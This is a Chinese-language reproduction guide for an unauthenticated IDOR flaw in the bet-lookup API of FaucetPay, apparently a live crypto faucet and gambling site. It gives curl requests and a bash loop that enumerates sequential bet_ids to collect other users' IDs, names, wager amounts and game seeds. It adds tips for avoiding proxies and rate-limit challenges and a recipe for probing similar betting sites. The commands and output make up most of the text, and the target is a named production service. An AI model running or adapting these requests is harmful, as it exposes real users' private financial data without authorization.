# FaucetPay /app-api/games/get-bet 未授权读取任意用户投注明细（IDOR / bet_id 可枚举）

## 1. 结论

`POST /app-api/games/get-bet` 只做“按 bet_id 查一条投注”的动作，**没有登录校验，也没有属主校验**。
`bet_id` 是全局自增的（实测相邻 id 属于不同用户），所以匿名即可按区间遍历，拉取全站用户的投注与结算明细：

```
user_id, user_name, game_id, coin, bet_amt, profit, payout,
client_seed, nonce, server_seed(揭示前为 null), revealed, win,
game_result   # 完整局面：牌面、点数、动作、BUSTED/WIN 等
```

同域 `/app-api/games/get-bets`（复数，列表接口）匿名访问返回 401 `{"ok":false,"message":"Not authenticated."}`，
说明整站并非公开游戏数据，只是**单条查询接口漏挂了鉴权判断**。

## 2. 前置条件

- 目标可达：`https://faucetpay.io`（或同套系统的其他入口域名）。
- 无需账号、Cookie、Authorization、CSRF token。
- 需要一个真实 `bet_id` 作为基线。来源：匿名公开下注流 `https://socket.faucetpay.io/chat/`
  （站点把最近下注实时广播出来，天然提供真实 id），或从任意已知 id 向其前后试探。
- 本机若挂着 HTTP 代理，必须 `--noproxy '*'`（Python 用 `requests(trust_env=False)`）。
  否则拿到的是代理页/改写后的响应，会把结论带歪 —— 这是本类第一误判源。

## 3. 复现步骤

### 步骤 1：单发定性（完全匿名）

```bash
curl -sS --noproxy '*' -A "Mozilla/5.0" \
  -H 'Content-Type: application/json' \
  -X POST https://faucetpay.io/app-api/games/get-bet \
  -d '{"bet_id":16533053390}'
```

期望：

```json
HTTP/2 200
{"ok":true,"bet":{"user_id":<uid>,"user_name":"<name>","game_id":"HILO","coin":"USDT",
 "bet_amt":"0.00001220","profit":"-0.00001220","payout":"0.00000",
 "client_seed":"<32hex>","nonce":19753,"server_seed":null,"revealed":0,"win":0,
 "game_result":{"status":"BUSTED","cards":[22,25],"actions":"L"}}}
```

### 步骤 2：属主校验对照（换相邻 id → 另一个用户）

```bash
curl -sS --noproxy '*' -H 'Content-Type: application/json' \
  -X POST https://faucetpay.io/app-api/games/get-bet \
  -d '{"bet_id":16533053690}'
```

期望：200，`bet.user_id` / `user_name` 与步骤 1 完全不同（实测相邻 id 分属两个不同账号），
且 `game_id` 可能是另一款游戏（如 BLACKJACK）。→ 证明「接口不认人，只认 id」。

### 步骤 3：阴性对照（排除“整站公开”的误报）

```bash
curl -sS --noproxy '*' -H 'Content-Type: application/json' \
  -X POST https://faucetpay.io/app-api/games/get-bets \
  -d '{"page":1,"pageSize":10}'
```

期望：`401 {"ok":false,"message":"Not authenticated."}`。
有了这条对照，才能把结论定为「单端点漏挂鉴权」而不是「游戏数据本来就公开」。

### 步骤 4：批量枚举（只读、限速、可控）

```bash
#!/bin/bash
T=https://faucetpay.io/app-api/games/get-bet
for id in $(seq 16533053000 16533053100); do
  r=$(curl -sS --noproxy '*' -m 10 -H 'Content-Type: application/json' \
        -X POST "$T" -d "{\"bet_id\":$id}")
  if echo "$r" | grep -q '"ok":true'; then
    echo "$id $(echo "$r" | grep -o '"user_id":[0-9]*,"user_name":"[^"]*"')"
  else
    echo "$id MISS"
  fi
  sleep 0.5   # 2 req/s
done
```

Python 版要点同上：`requests.Session(trust_env=False)`、每请求间隔 ≥0.5s、记录已取 id 支持断点续跑、
落盘前把 `user_name` 掩码成 `u***`。

## 4. 判据

| 响应 | 判定 |
|---|---|
| `200 {"ok":true,"bet":{...}}` 含 user_id/amount/client_seed/game_result | **成立**：越权读 |
| `401` 或 `{"ok":false,"message":"Not authenticated."}` | 该端点已修 |
| `{"ok":false,...}` 提示注单不存在 | **不代表修复**，换了不存在的 id，先用公开流里的新 id 复核 |
| 200 但 body 是 HTML / 代理错误页 | 代理干扰，去掉代理重发 |

## 5. 常见失败原因

1. **没走直连**：本地 mitm 代理改写状态码/体积，表现为“200 但内容不对”。统一 `--noproxy '*'`。
2. **bet_id 太旧/不存在**：自增表可能被清理或分表，取公开流里的最新 id 做基线。
3. **请求头不对**：缺 `Content-Type: application/json` 常被网关回 400/403，看起来像已修复。
4. **带了自己的登录态**：Cookie 会让服务端按当前账号过滤，测不出越权，必须匿名。
5. **频率过高**：429/CF 挑战页，退避 60s、降至 ≤1 req/s。

## 6. 影响面与延伸

- 泄露全站用户的下注金额、币种、盈亏、payout、游戏局面，属于业务与行为数据泄露。
- `client_seed` + `nonce` 组合在 `server_seed` 揭示后可复算公平性，反过来也可用于关联同一用户的任意多个注单。
- `user_id` / `user_name` 双字段返回，可配合其它接口做用户枚举与画像。
- 同类白标/博彩/竞猜站常用 `bet_id`、`order_id`、`round_id` 这类自增主键做单条查询，见到 `/api/.../get-xxx` 单条形态
  先无凭据打一发，再用相邻 id 验证属主校验，再用复数列表接口做阴性对照。